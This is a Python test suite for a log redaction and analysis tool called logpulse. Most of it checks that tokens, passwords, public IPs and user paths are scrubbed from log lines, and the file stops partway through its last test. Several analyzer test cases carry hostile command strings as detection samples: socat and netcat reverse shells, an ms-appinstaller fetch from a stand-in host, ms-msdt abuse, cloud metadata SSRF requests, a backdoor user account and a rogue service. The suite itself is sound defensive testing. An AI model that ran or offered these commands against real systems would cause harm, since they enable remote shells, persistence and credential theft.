"""Tests for secret, credential, URL userinfo, and public IPv4/IPv6 redaction."""

from __future__ import annotations

from logpulse.redactor import Redactor, is_private_ipv4, is_private_ipv6


def test_private_ipv4_classification() -> None:
    assert is_private_ipv4("10.0.0.1") is True
    assert is_private_ipv4("172.16.5.4") is True
    assert is_private_ipv4("172.31.255.254") is True
    assert is_private_ipv4("192.168.1.100") is True
    assert is_private_ipv4("127.0.0.1") is True
    assert is_private_ipv4("169.254.10.1") is True

    assert is_private_ipv4("8.8.8.8") is False
    assert is_private_ipv4("45.33.32.156") is False
    assert is_private_ipv4("93.184.216.34") is False
    assert is_private_ipv4("198.51.100.42") is False
    assert is_private_ipv4("203.0.113.77") is False
    assert is_private_ipv4("999.999.1.1") is False


def test_redacts_secrets_tokens_userinfo_and_public_ips() -> None:
    redactor = Redactor()
    raw = (
        "db=postgresql://svc_user:TopSecretPass99!@10.0.1.25:5432/prod "
        "Authorization: Bearer abcdef1234567890xyz "
        "jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjMifQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c "
        "api_key=sk-proj-testkey1234567890abcdef "
        'password="MyPassword123" '
        "src=45.33.32.156 dst=192.168.1.50 peer=8.8.8.8:53"
    )
    scrubbed = redactor.redact(raw)

    assert "TopSecretPass99!" not in scrubbed
    assert "svc_user" not in scrubbed
    assert "postgresql://[REDACTED-CREDENTIAL]@10.0.1.25:5432/prod" in scrubbed
    assert "abcdef1234567890xyz" not in scrubbed
    assert "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c" not in scrubbed
    assert "sk-proj-testkey1234567890abcdef" not in scrubbed
    assert "MyPassword123" not in scrubbed
    assert "45.33.32.156" not in scrubbed
    assert "8.8.8.8" not in scrubbed

    assert "[REDACTED-IP]" in scrubbed
    assert "[REDACTED-IP]:53" in scrubbed
    # Private IPs remain intact
    assert "10.0.1.25" in scrubbed
    assert "192.168.1.50" in scrubbed

    assert redactor.stats["userinfo_redactions"] >= 1
    assert redactor.stats["token_redactions"] >= 2
    assert redactor.stats["secret_redactions"] >= 2
    assert redactor.stats["ip_redactions"] == 2


def test_redaction_preserves_syslog_auth_phrase_and_is_idempotent() -> None:
    redactor = Redactor()
    line = "Failed password for invalid user admin from 198.51.100.42 port 51001 ssh2"
    once = redactor.redact(line)
    twice = redactor.redact(once)

    assert "Failed password for invalid user admin" in once
    assert "198.51.100.42" not in once
    assert "[REDACTED-IP]" in once
    assert once == twice


def test_redact_obj_recursive() -> None:
    redactor = Redactor()
    payload = {
        "client": "93.184.216.34",
        "internal": "10.0.0.5",
        "nested": [{"url": "https://alice:hunter2@api.example.com/v1"}],
    }
    cleaned = redactor.redact_obj(payload)
    assert cleaned["client"] == "[REDACTED-IP]"
    assert cleaned["internal"] == "10.0.0.5"
    assert "hunter2" not in cleaned["nested"][0]["url"]
    assert "[REDACTED-CREDENTIAL]" in cleaned["nested"][0]["url"]


def test_redacts_json_authorization_basic_and_bearer() -> None:
    redactor = Redactor()
    raw = '{"Authorization": "Basic dXNlcjpwYXNzMTIz", "note": "Bearer mySecretToken12345"}'
    scrubbed = redactor.redact(raw)
    assert "dXNlcjpwYXNzMTIz" not in scrubbed
    assert "mySecretToken12345" not in scrubbed
    assert "[REDACTED-TOKEN]" in scrubbed


def test_redacts_escaped_quotes_hyphenated_headers_and_preserves_query_email() -> None:
    redactor = Redactor()
    raw = (
        '{"password": "abc\\"Secret123", "ok": 1} '
        "X-API-Key: myHeaderKey987654 "
        "Authorization: ApiKey rawApiKey555 "
        "GET https://example.com?email=alice@example.com HTTP/1.1"
    )
    scrubbed = redactor.redact(raw)
    assert "Secret123" not in scrubbed
    assert "abc" not in scrubbed
    assert "myHeaderKey987654" not in scrubbed
    assert "rawApiKey555" not in scrubbed
    assert "[REDACTED-SECRET]" in scrubbed
    assert "[REDACTED-TOKEN]" in scrubbed
    assert "https://example.com?email=alice@example.com" in scrubbed


def test_private_ipv6_classification() -> None:
    assert is_private_ipv6("::1") is True
    assert is_private_ipv6("[::1]") is True
    assert is_private_ipv6("::") is True
    assert is_private_ipv6("fe80::1") is True
    assert is_private_ipv6("fe80::1%eth0") is True
    assert is_private_ipv6("fc00::1") is True
    assert is_private_ipv6("fd12:3456:789a::1") is True
    assert is_private_ipv6("::ffff:127.0.0.1") is True
    assert is_private_ipv6("::ffff:10.0.0.5") is True
    assert is_private_ipv6("::ffff:192.168.1.10") is True

    assert is_private_ipv6("2001:4860:4860::8888") is False
    assert is_private_ipv6("2001:db8::1") is False
    assert is_private_ipv6("2606:4700:4700::1111") is False
    assert is_private_ipv6("::ffff:8.8.8.8") is False
    assert is_private_ipv6("::ffff:203.0.113.77") is False
    assert is_private_ipv6("namespace::Class") is False
    assert is_private_ipv6("ollama::llama") is False


def test_redacts_public_ipv6_mapped_bracketed_and_host_prefixed() -> None:
    redactor = Redactor()
    raw = (
        "dns=2001:4860:4860::8888 "
        "full=2001:0db8:85a3:0000:0000:8a2e:0370:7334 "
        "mapped=::ffff:8.8.8.8 "
        "mapped_port=::ffff:203.0.113.77:443 "
        "bracket=[2001:4860:4860::8888]:443 "
        "url=https://svc:TopSecret99@[2001:4860:4860::8888]:8443/v1 "
        "prefixed=host:2001:4860:4860::8888 "
        "node=web01:2606:4700:4700::1111 "
        "local_v6=::1 link=fe80::1%eth0 ula=fc00::1 ula2=fd12:3456:789a::1 "
        "mapped_priv=::ffff:192.168.1.50 bracket_priv=[::1]:8080 host_priv=host:fe80::1"
    )
    once = redactor.redact(raw)
    twice = redactor.redact(once)

    assert once == twice
    for secret_or_ip in (
        "2001:4860:4860::8888",
        "2001:0db8:85a3:0000:0000:8a2e:0370:7334",
        "::ffff:8.8.8.8",
        "8.8.8.8",
        "203.0.113.77",
        "2606:4700:4700::1111",
        "TopSecret99",
    ):
        assert secret_or_ip not in once

    assert "dns=[REDACTED-IP]" in once
    assert "full=[REDACTED-IP]" in once
    assert "mapped=[REDACTED-IP]" in once
    assert "mapped_port=[REDACTED-IP]:443" in once
    assert "bracket=[REDACTED-IP]:443" in once
    assert "url=https://[REDACTED-CREDENTIAL]@[REDACTED-IP]:8443/v1" in once
    assert "prefixed=host:[REDACTED-IP]" in once
    assert "node=web01:[REDACTED-IP]" in once

    # Private / loopback / link-local IPv6 addresses must remain intact
    assert "local_v6=::1" in once
    assert "link=fe80::1%eth0" in once
    assert "ula=fc00::1" in once
    assert "ula2=fd12:3456:789a::1" in once
    assert "mapped_priv=::ffff:192.168.1.50" in once
    assert "bracket_priv=[::1]:8080" in once
    assert "host_priv=host:fe80::1" in once
    assert redactor.stats["ip_redactions"] == 8


def test_preserves_non_ip_double_colon_namespaces_timestamps_and_invalid_ipv6() -> None:
    redactor = Redactor()
    raw = (
        "cpp=namespace::Class model=ollama::llama tricky=ollama::dead "
        "mod=foo::1 time=12:34:56 mac=00:11:22:33:44:55 "
        "bad9=2001:db8:1:2:3:4:5:6:7 bad_dbl=2001:db8::1::2 "
        "unspec=:: "
        "arn=arn:aws:iam::123456789012:role/MyRole "
        "uuid=urn:uuid:123e4567-e89b-12d3-a456-426614174000"
    )
    scrubbed = redactor.redact(raw)
    assert scrubbed == raw
    assert redactor.stats["ip_redactions"] == 0


def test_redacts_hyphen_and_arrow_delimited_ipv6_while_preserving_hyphenated_private_hosts() -> None:
    redactor = Redactor()
    raw = (
        "arrow=2001:4860:4860::8888->fe80::1 "
        "host_arrow=host:2001:4860:4860::8888->fe80::1 "
        "range=2001:4860:4860::8888-2001:4860:4860::8844 "
        "priv_pub=fe80::1-2001:4860:4860::8888 "
        "iface=eth0-::ffff:8.8.8.8 "
        "hyphen_host_pub=web-01:2001:4860:4860::8888 "
        "hyphen_host_priv=web-01:fe80::1 "
        "upper=::FFFF:8.8.8.8 upper_priv=FE80::1"
    )
    once = redactor.redact(raw)
    twice = redactor.redact(once)

    assert once == twice
    assert "2001:4860:4860::8888" not in once
    assert "2001:4860:4860::8844" not in once
    assert "::FFFF:8.8.8.8" not in once
    assert "8.8.8.8" not in once

    assert "arrow=[REDACTED-IP]->fe80::1" in once
    assert "host_arrow=host:[REDACTED-IP]->fe80::1" in once
    assert "range=[REDACTED-IP]-[REDACTED-IP]" in once
    assert "priv_pub=fe80::1-[REDACTED-IP]" in once
    assert "iface=eth0-[REDACTED-IP]" in once
    assert "hyphen_host_pub=web-01:[REDACTED-IP]" in once
    assert "hyphen_host_priv=web-01:fe80::1" in once
    assert "upper=[REDACTED-IP]" in once
    assert "upper_priv=FE80::1" in once
    assert redactor.stats["ip_redactions"] == 8


def test_redacts_groq_anthropic_sendgrid_and_aq_tokens() -> None:
    redactor = Redactor()
    sample = (
        "groq=gsk_AbCdEfGhIjKlMnOpQrStUv "
        "claude=sk-ant-api03-1234567890abcdef "
        "sg=SG.abcdef123456.xyz987654321 "
        "pplx=pplx-1234567890abcdef1234 "
        "aq=AQ.1234567890abcdef1234"
    )
    scrubbed = redactor.redact(sample)
    for tok in (
        "gsk_AbCdEfGhIjKlMnOpQrStUv",
        "sk-ant-api03-1234567890abcdef",
        "SG.abcdef123456.xyz987654321",
        "pplx-1234567890abcdef1234",
        "AQ.1234567890abcdef1234",
    ):
        assert tok not in scrubbed
    assert scrubbed.count("[REDACTED-API-KEY]") == 5
    assert redactor.stats["secret_redactions"] >= 5


def test_redacts_windows_user_profile_paths_idempotently() -> None:
    redactor = Redactor()
    sample = r"Event path C:\Users\abdelrahman\Desktop\secret.log and staging C:\Users\Public\stage.ps1"
    once = redactor.redact(sample)
    assert r"C:\Users\[REDACTED-USER]\Desktop\secret.log" in once
    assert r"C:\Users\Public\stage.ps1" in once
    assert "abdelrahman" not in once
    before_stats = dict(redactor.stats)
    twice = redactor.redact(once)
    assert twice == once
    assert redactor.stats == before_stats


def test_redacts_forward_slash_win_paths_and_token_auth_idempotently() -> None:
    redactor = Redactor()
    sample = "path=C:/Users/abdelrahman/logs/a.txt pub=C:/Users/Public/ok.txt Authorization: Token myTok123456 Token loneTok9876"
    once = redactor.redact(sample)
    assert "C:/Users/[REDACTED-USER]/logs/a.txt" in once
    assert "C:/Users/Public/ok.txt" in once
    assert "abdelrahman" not in once
    assert "myTok123456" not in once
    assert "loneTok9876" not in once
    before_stats = dict(redactor.stats)
    twice = redactor.redact(once)
    assert twice == once
    assert redactor.stats == before_stats


def test_redacts_proxy_auth_raw_auth_prose_safe_basic_and_github_variants() -> None:
    redactor = Redactor()
    sample = (
        "Proxy-Authorization: Basic dXNlcjpwYXNz "
        "Authorization: rawtok444 "
        "x-goog-api-key: goog_9988 "
        "ghs_serviceToken1234 github_pat_1234567890abcd "
        "Basic docs explain Token bucket limits "
        r"C:\Users\All Users\Shared\cfg.ini"
    )
    once = redactor.redact(sample)
    assert "Proxy-Authorization: Basic [REDACTED-TOKEN]" in once
    assert "dXNlcjpwYXNz" not in once
    assert "Authorization: [REDACTED-TOKEN]" in once
    assert "rawtok444" not in once
    assert "goog_9988" not in once
    assert "ghs_serviceToken1234" not in once
    assert "github_pat_1234567890abcd" not in once
    assert "Basic docs explain Token bucket limits" in once
    assert r"C:\Users\All Users\Shared\cfg.ini" in once
    before_stats = dict(redactor.stats)
    twice = redactor.redact(once)
    assert twice == once
    assert redactor.stats == before_stats


def test_redacts_linux_home_paths_and_12char_provider_keys_idempotently() -> None:
    redactor = Redactor()
    sample = (
        "home=/home/abdelrahman/.ssh/id_ed25519 "
        "k1=sk-live-AbCdEf123456 k2=gsk_AbCdEf123456 k3=pplx-AbCdEf123456 k4=AIzaAbCdEf1234567890"
    )
    once = redactor.redact(sample)
    assert "/home/[REDACTED-USER]/.ssh/id_ed25519" in once
    for leaked in ("abdelrahman", "sk-live-AbCdEf123456", "gsk_AbCdEf123456", "pplx-AbCdEf123456", "AIzaAbCdEf1234567890"):
        assert leaked not in once
    before_stats = dict(redactor.stats)
    twice = redactor.redact(once)
    assert twice == once
    assert redactor.stats == before_stats


def test_redacts_cli_flag_secrets_12char_aq_sg_hf_and_semicolon_path_boundaries() -> None:
    redactor = Redactor()
    sample = (
        "--api-key cliSecret99 --password qSec88 "
        "aq=AQ.Abcdef123456 sg=SG.Abcdef123456 hf=hf_ab-cd_123456 "
        r"win=C:\Users\Abdelrahman;cmd=ok nix=/home/abdelrahman;id "
        "Token bucket ok"
    )
    once = redactor.redact(sample)
    assert once.startswith("--api-key [REDACTED-SECRET] --password [REDACTED-SECRET]")
    for leaked in ("cliSecret99", "qSec88", "AQ.Abcdef123456", "SG.Abcdef123456", "hf_ab-cd_123456", "Abdelrahman", "abdelrahman"):
        assert leaked not in once
    assert r"C:\Users\[REDACTED-USER];cmd=ok" in once
    assert "/home/[REDACTED-USER];id" in once
    assert "Token bucket ok" in once
    before_stats = dict(redactor.stats)
    assert redactor.redact(once) == once
    assert redactor.stats == before_stats


def test_redacts_trailing_dot_ipv4_and_bracketed_values_while_preserving_oids() -> None:
    redactor = Redactor()
    sample = (
        "Blocked peer 203.0.113.5. Log file_198.51.100.9.log "
        "oid=1.2.3.4.5 snmp=1.3.6.1.4.1 "
        r"[token=BracketSec99] [C:\Users\abdelrahman] [/home/abdelrahman]"
    )
    once = redactor.redact(sample)
    assert "Blocked peer [REDACTED-IP]." in once
    assert "file_[REDACTED-IP].log" in once
    assert "203.0.113.5" not in once
    assert "198.51.100.9" not in once
    assert "oid=1.2.3.4.5" in once
    assert "snmp=1.3.6.1.4.1" in once
    assert "[token=[REDACTED-SECRET]]" in once
    assert r"[C:\Users\[REDACTED-USER]]" in once
    assert "[/home/[REDACTED-USER]]" in once
    before_stats = dict(redactor.stats)
    assert redactor.redact(once) == once
    assert redactor.stats == before_stats


def test_redacts_json_comma_brace_paren_and_whitespace_user_paths_idempotently() -> None:
    import json

    redactor = Redactor()
    json_line = (
        r'{"win":"C:\\Users\\abdelrahman","nix":"/home/abdelrahman",'
        r'"pub":"C:/Users/Public","brew":"/home/linuxbrew"}'
    )
    scrubbed_json = redactor.redact(json_line)
    parsed = json.loads(scrubbed_json)
    assert parsed["win"] == r"C:\Users\[REDACTED-USER]"
    assert parsed["nix"] == "/home/[REDACTED-USER]"
    assert parsed["pub"] == "C:/Users/Public"
    assert parsed["brew"] == "/home/linuxbrew"

    delimited = (
        r"win=C:\Users\abdelrahman,role=admin "
        "nix=/home/abdelrahman} "
        r"(C:\Users\abdelrahman) (/home/abdelrahman) "
        r"logged C:\Users\abdelrahman ok "
        r"safe=C:\Users\All Users\Shared\cfg.ini safe2=/home/linuxbrew,"
    )
    once = redactor.redact(delimited)
    assert "abdelrahman" not in once
    assert r"win=C:\Users\[REDACTED-USER],role=admin" in once
    assert "nix=/home/[REDACTED-USER]}" in once
    assert r"(C:\Users\[REDACTED-USER])" in once
    assert "(/home/[REDACTED-USER])" in once
    assert r"logged C:\Users\[REDACTED-USER] ok" in once
    assert r"safe=C:\Users\All Users\Shared\cfg.ini" in once
    assert "safe2=/home/linuxbrew," in once
    before_stats = dict(redactor.stats)
    assert redactor.redact(once) == once
    assert redactor.stats == before_stats


def test_redacts_paren_bracket_auth_kv_and_short_sendgrid_idempotently() -> None:
    redactor = Redactor()
    sample = (
        "hdr=(Authorization: Bearer secretTok99) "
        "arr=[Authorization: Token bracketTok88] "
        "cfg=(api_key=parenSec77) "
        "sg=SG.abcdefgh.ijkl"
    )
    once = redactor.redact(sample)
    assert "hdr=(Authorization: Bearer [REDACTED-TOKEN])" in once
    assert "arr=[Authorization: Token [REDACTED-TOKEN]]" in once
    assert "cfg=(api_key=[REDACTED-SECRET])" in once
    assert "sg=[REDACTED-API-KEY]" in once
    for leaked in ("secretTok99", "bracketTok88", "parenSec77", "SG.abcdefgh.ijkl"):
        assert leaked not in once
    before_stats = dict(redactor.stats)
    assert redactor.redact(once) == once
    assert redactor.stats == before_stats


def test_cycle349_nonnumeric_port_extended_secrets_ancestor_symlinks_bool_flags_and_shell_rules(tmp_path, monkeypatch) -> None:
    import types
    import pytest
    import logpulse.redactor as lp_red
    from logpulse.cli import _run_analyze, resolve_input_paths
    from logpulse.storage import SummaryStore
    from logpulse.analyzer import AnalyzerConfig, analyze_paths

    # 1. nonnumeric port password scrubbing, extended KV secrets & non-str handling idempotently
    redactor = Redactor()
    sample = (
        "nonnumeric port: 'mailPass99@smtp.example.org' "
        "proxy_password=pxSec11 smtp_pass=smSec22 session_token=stSec33 "
        "id_token=idSec44 csrf_token=csSec55 x_csrf_token=xsSec66"
    )
    once = redactor.redact(sample)
    for secret in ("mailPass99", "pxSec11", "smSec22", "stSec33", "idSec44", "csSec55", "xsSec66"):
        assert secret not in once
    assert "nonnumeric port: '[REDACTED-CREDENTIAL]@smtp.example.org'" in once
    snap_stats = dict(redactor.stats)
    assert redactor.redact(once) == once
    assert redactor.stats == snap_stats
    assert redactor.redact(None) == ""
    assert redactor.redact(42) == "42"

    # 2. Ancestor junction/symlink blocking in atomic_write_text, SummaryStore & CLI --out-dir
    grandparent = tmp_path / "gp"
    nested = grandparent / "sub"
    nested.mkdir(parents=True)
    nested_log = nested / "app.log"
    nested_log.write_text("2026-12-07 10:00:00 ERROR failed login\n", encoding="utf-8")
    with monkeypatch.context() as m:
        m.setattr(lp_red, "is_symlink_or_reparse", lambda p: lp_red.Path(str(p)) == grandparent)
        with pytest.raises(ValueError, match="ancestor"):
            lp_red.atomic_write_text(nested / "out.json", "{}")
        with pytest.raises(ValueError, match="symlink/reparse"):
            SummaryStore(nested / "db.sqlite3")
        assert resolve_input_paths([str(nested_log)]) == []

        bad_args = types.SimpleNamespace(
            burst_window=True,
            burst_threshold=5,
            auth_window=60,
            auth_threshold=5,
            probe_window=60,
            probe_threshold=3,
            latency_ms=500.0,
            out_dir=str(tmp_path / "ok"),
        )
        assert _run_analyze(bad_args) == 2

    # 3. Analyzer detects socat reverse shell, nc -e, and ms-msdt execution URI patterns
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    for msg, expected in (
        ("socat tcp-connect:198.51.100.10:4444 exec:/bin/sh", "linux_shell_cradle"),
        ("nc -e /bin/sh 198.51.100.10 4444", "linux_shell_cradle"),
        ("explorer ms-msdt:/id PCWDiagnostic /skip force", "lolbin_staging_exec"),
        ("cmd ms-appinstaller:?source=https://evil.test/a.appinstaller", "lolbin_staging_exec"),
    ):
        entry = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(entry) == expected


def test_cycle_370_imds_persistence_non_str_ipv4_and_db_connect_guards(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify non-str IP checks, Azure/Oracle IMDS & service/user persistence rules, and post-init DB junction guard."""
    import pytest
    from logpulse import redactor as lp_red
    from logpulse.analyzer import classify_recon_probe, decode_encoded_ps, normalize_obfuscated_command
    from logpulse.models import LogEntry, LogFormat, Severity
    from logpulse.storage import SummaryStore

    assert lp_red.is_private_ipv4(None) is False  # type: ignore[arg-type]
    assert lp_red.is_private_ipv4(123) is False  # type: ignore[arg-type]
    assert lp_red.is_private_ipv6(None) is False  # type: ignore[arg-type]
    assert normalize_obfuscated_command(123) == ""  # type: ignore[arg-type]
    assert decode_encoded_ps(123) is None  # type: ignore[arg-type]

    for msg, expected in (
        ("GET http://168.63.129.16/machine?comp=goalstate", "ssrf_cloud_metadata"),
        ("GET http://192.0.0.192/opc/v2/instance/", "ssrf_cloud_metadata"),
        ("GET http://metadata.azure.internal/metadata/instance", "ssrf_cloud_metadata"),
        ("cmd /c net user backdoor Pass123! /add", "lolbin_staging_exec"),
        ("sc.exe create EvilSvc binPath= C:\\ProgramData\\svc.exe", "lolbin_staging_exec"),
    ):
        entry = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(entry) == expected

    store = SummaryStore(tmp_path / "safe" / "runs.sqlite3")
    with monkeypatch.context() as m:
        m.setattr(lp_red, "is_symlink_or_reparse", lambda _p: True)
        with pytest.raises(ValueError, match="symlink/reparse"):
            store.get_run("r1")


def test_cycle_383_bare_zone_ipv6_xsrf_and_padded_ipv4_guards() -> None:
    """Verify bare/bracketed/prefixed %zone IPv6 scrubbing, XSRF/csrftoken redaction, and whitespace is_private_ipv4."""
    from logpulse.redactor import Redactor, is_private_ipv4

    assert is_private_ipv4(" 127.0.0.1 ") is True
    assert is_private_ipv4("   ") is False

    red = Redactor()
    sample = (
        "br=[2001:db8::1%eth0] bare=2001:db8::2%wlan0 host=web-01:2001:db8::3%eth0. "
        "lan=[fe80::1%eth0] bare_lan=fe80::2%wlan0 X-XSRF-Token: xsrfSec1 csrftoken=csrfTok2 xsrf_token=xTok3"
    )
    once = red.redact(sample)
    twice = red.redact(once)
    assert once == twice
    assert "br=[REDACTED-IP]" in once
    assert "bare=[REDACTED-IP]" in once
    assert "host=web-01:[REDACTED-IP]." in once
    assert "lan=[fe80::1%eth0]" in once
    assert "bare_lan=fe80::2%wlan0" in once
    for leak in ("2001:db8::1", "2001:db8::2", "2001:db8::3", "%wlan0", "xsrfSec1", "csrfTok2", "xTok3"):
        if leak == "%wlan0":
            # Bare public zone %wlan0 must not remain after bare=[REDACTED-IP], only on bare_lan=fe80::2%wlan0
            assert "bare=[REDACTED-IP]%wlan0" not in once
        else:
            assert leak not in once


def test_cycle_404_apikey_stat_guard_ps_encoded_and_apache_ipv6(tmp_path, monkeypatch) -> None:
    """Verify standalone ApiKey/Api-Key scrubbing, non-st_mode lstat guard, -encoded decode, and Apache IPv6 parsing."""
    import base64
    from types import SimpleNamespace
    import logpulse.redactor as lp_red
    from logpulse.analyzer import decode_encoded_ps
    from logpulse.parsers import parse_line

    red = lp_red.Redactor()
    sample = (
        "Authorization: ApiKey Secret~Key_987654 "
        "Proxy-Authorization: Api-Key Proxy~Secret_1234 "
        "standalone ApiKey standalone~Key12345 "
        "standalone2 Api-Key standalone~ApiKey99"
    )
    once = red.redact(sample)
    assert once == red.redact(once)
    for leak in ("Secret~Key_987654", "Proxy~Secret_1234", "standalone~Key12345", "standalone~ApiKey99"):
        assert leak not in once
    assert once.count("[REDACTED-TOKEN]") == 4

    probe = tmp_path / "probe.txt"
    probe.write_text("ok", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(lp_red.os.path, "islink", lambda _p: False)
        mp.setattr(lp_red.os, "lstat", lambda _p: SimpleNamespace(st_file_attributes=0))
        assert lp_red.is_symlink_or_reparse(probe) is False

    b64_payload = base64.b64encode("Write-Host 'hello-ps'".encode("utf-16-le")).decode("ascii")
    assert decode_encoded_ps(f"powershell.exe -encoded {b64_payload}") == "Write-Host 'hello-ps'"

    apache_v6_port = parse_line(
        "[Sat Dec 05 03:15:20.123456 2026] [core:error] [pid 1234] [client 2001:db8::1:54321] AH01630: denied",
        "err.log",
        1,
    )
    assert apache_v6_port is not None and apache_v6_port.client_ip == "2001:db8::1"
    apache_v6_bracketed = parse_line(
        "[Sat Dec 05 03:15:20.123456 2026] [core:error] [pid 1234] [client [2001:db8::2]:8080] AH01630: denied",
        "err.log",
        2,
    )
    assert apache_v6_bracketed is not None and apache_v6_bracketed.client_ip == "2001:db8::2"
    apache_v6_bare = parse_line(
        "[Sat Dec 05 03:15:20.123456 2026] [core:error] [pid 1234] [client 2001:db8:0:0:0:0:2:1] AH01630: denied",
        "err.log",
        3,
    )
    assert apache_v6_bare is not None and apache_v6_bare.client_ip == "2001:db8:0:0:0:0:2:1"


def test_cycle_428_kv_scheme_preserve_cli_flags_fail_closed_toctou_and_bounded_templates(
    tmp_path, monkeypatch
) -> None:
    """Verify non-auth KV+scheme preservation, CLI flags, fail-closed symlinks, TOCTOU, and bounded templates."""
    import stat
    from types import SimpleNamespace
    import pytest
    import logpulse.analyzer as analyzer
    import logpulse.redactor as lp_red
    import logpulse.reporter as reporter

    red = lp_red.Redactor()
    sample = (
        "token=ApiKey Secret~Key_1234 "
        "secret=Bearer Bearer~Sec_88 "
        "--api-key Secret~Key_1234 "
        "-api-key singleHyphen99 "
        "note=the apikey is missing "
        "non-secret value"
    )
    once = red.redact(sample)
    for leak in ("Secret~Key_1234", "Bearer~Sec_88", "singleHyphen99"):
        assert leak not in once
    assert "token=ApiKey [REDACTED-TOKEN]" in once
    assert "secret=Bearer [REDACTED-TOKEN]" in once
    assert "--api-key [REDACTED-SECRET]" in once
    assert "-api-key [REDACTED-SECRET]" in once
    assert "the apikey is missing" in once
    assert "non-secret value" in once
    snap = dict(red.stats)
    assert red.redact(once) == once
    assert red.stats == snap

    for bad_path in (None, "", "   ", "bad\x01file.log"):
        assert lp_red.is_symlink_or_reparse(bad_path) is True
        assert lp_red.has_symlink_or_reparse_ancestor(bad_path) is True

    with monkeypatch.context() as mp:
        def _perm(_p):
            raise PermissionError("blocked")

        mp.setattr(lp_red.os.path, "islink", lambda _p: False)
        mp.setattr(lp_red.os, "lstat", _perm)
        assert lp_red.is_symlink_or_reparse(tmp_path / "perm.log") is True

    out_file = tmp_path / "race.txt"
    with monkeypatch.context() as mp:
        calls = {"n": 0}
        orig_anc = lp_red.has_symlink_or_reparse_ancestor

        def _flip_ancestor(p):
            if str(p) == str(out_file):
                calls["n"] += 1
                if calls["n"] >= 3:
                    return True
            return orig_anc(p)

        mp.setattr(lp_red, "has_symlink_or_reparse_ancestor", _flip_ancestor)
        with pytest.raises(ValueError, match="symlink/reparse"):
            lp_red.atomic_write_text(out_file, "blocked")
    assert not out_file.exists()
    assert list(tmp_path.glob(".lp_*.tmp")) == []

    small = tmp_path / "small.txt"
    lp_red.atomic_write_text(small, "hello lp")
    assert lp_red.read_safe_text_file(small, max_bytes=32) == "hello lp"
    with pytest.raises(ValueError, match="maximum safe byte limit"):
        lp_red.read_safe_text_file(small, max_bytes=4)
    with monkeypatch.context() as mp:
        mp.setattr(lp_red.os.path, "islink", lambda _p: False)
        mp.setattr(
            lp_red.os,
            "lstat",
            lambda _p: SimpleNamespace(st_mode=stat.S_IFIFO | 0o600, st_file_attributes=0),
        )
        with pytest.raises(ValueError, match="non-regular"):
            lp_red.read_safe_text_file(small, max_bytes=32)

    tpl_dir = tmp_path / "tpl"
    tpl_dir.mkdir()
    (tpl_dir / "report.html").write_text("x" * (2 * 1024 * 1024 + 32), encoding="utf-8")
    with pytest.raises(ValueError, match="maximum safe byte limit"):
        reporter._load_template("report.html", templates_dir=tpl_dir)

    gp = tmp_path / "gp_dir"
    nested = gp / "sub"
    nested.mkdir(parents=True)
    nested_log = nested / "app.log"
    nested_log.write_text("2026-12-08 02:30:00 INFO ok\n", encoding="utf-8")
    summary = analyzer.analyze_paths([nested_log])
    with monkeypatch.context() as mp:
        mp.setattr(lp_red, "is_symlink_or_reparse", lambda p: lp_red.Path(str(p)) == gp)
        with pytest.raises(ValueError, match="symlink/reparse"):
            analyzer.analyze_paths([nested_log])
        with pytest.raises(ValueError, match="symlink/reparse"):
            reporter.export_bundle(summary, nested / "out")


def test_cycle_450_hyphen_bearer_nodeids_fail_closed_pathlike_toctou_and_iter_parse_guards(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify hyphenated Bearer nodeids, fail-closed PathLike/islink guards, dev/ino TOCTOU parity, and direct iter_parse_file safety."""
    import errno
    import stat
    from types import SimpleNamespace
    import pytest
    import logpulse.parsers as lp_parsers
    import logpulse.redactor as lp_red

    # 1. Hyphenated Bearer nodeids redact while compound prose phrases stay intact idempotently
    red = lp_red.Redactor()
    raw = (
        "non-bearer header; non-bearer check-up; non-secret value; post-token summary; "
        "node[foo-Bearer tokNode88] [203.0.113.55-Bearer tokSecret77]"
    )
    scrubbed = red.redact(raw)
    snap = dict(red.stats)
    assert red.redact(scrubbed) == scrubbed
    assert red.stats == snap
    for prose in ("non-bearer header", "non-bearer check-up", "non-secret value", "post-token summary"):
        assert prose in scrubbed
    for leak in ("tokNode88", "tokSecret77", "203.0.113.55"):
        assert leak not in scrubbed
    assert "node[foo-Bearer [REDACTED-TOKEN]]" in scrubbed
    assert "[[REDACTED-IP]-Bearer [REDACTED-TOKEN]]" in scrubbed

    # 2. Fail-closed path coercing & islink OSError guards
    for bad_path in (None, 123, "", "   ", "bad\x00.log"):
        assert lp_red.is_symlink_or_reparse(bad_path) is True  # type: ignore[arg-type]
        assert lp_red.has_symlink_or_reparse_ancestor(bad_path) is True  # type: ignore[arg-type]

    sample = tmp_path / "app.log"
    sample.write_text("2026-12-08 04:00:00 INFO ready\n", encoding="utf-8")

    with monkeypatch.context() as mp:
        mp.setattr(lp_red.os.path, "islink", lambda _p: (_ for _ in ()).throw(OSError(errno.ELOOP, "loop")))
        assert lp_red.is_symlink_or_reparse(sample) is True

    # 3. read_safe_text_file pre-open size guard, missing file error, (st_dev, st_ino) TOCTOU swap, and fstat size guard
    with pytest.raises(ValueError, match="not found"):
        lp_red.read_safe_text_file(tmp_path / "missing.txt")

    with monkeypatch.context() as mp:
        mp.setattr(lp_red, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(lp_red, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(
            lp_red.os,
            "lstat",
            lambda _p: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_size=999999, st_dev=1, st_ino=10),
        )
        with pytest.raises(ValueError, match="maximum safe byte limit"):
            lp_red.read_safe_text_file(sample, max_bytes=64)

        mp.setattr(
            lp_red.os,
            "lstat",
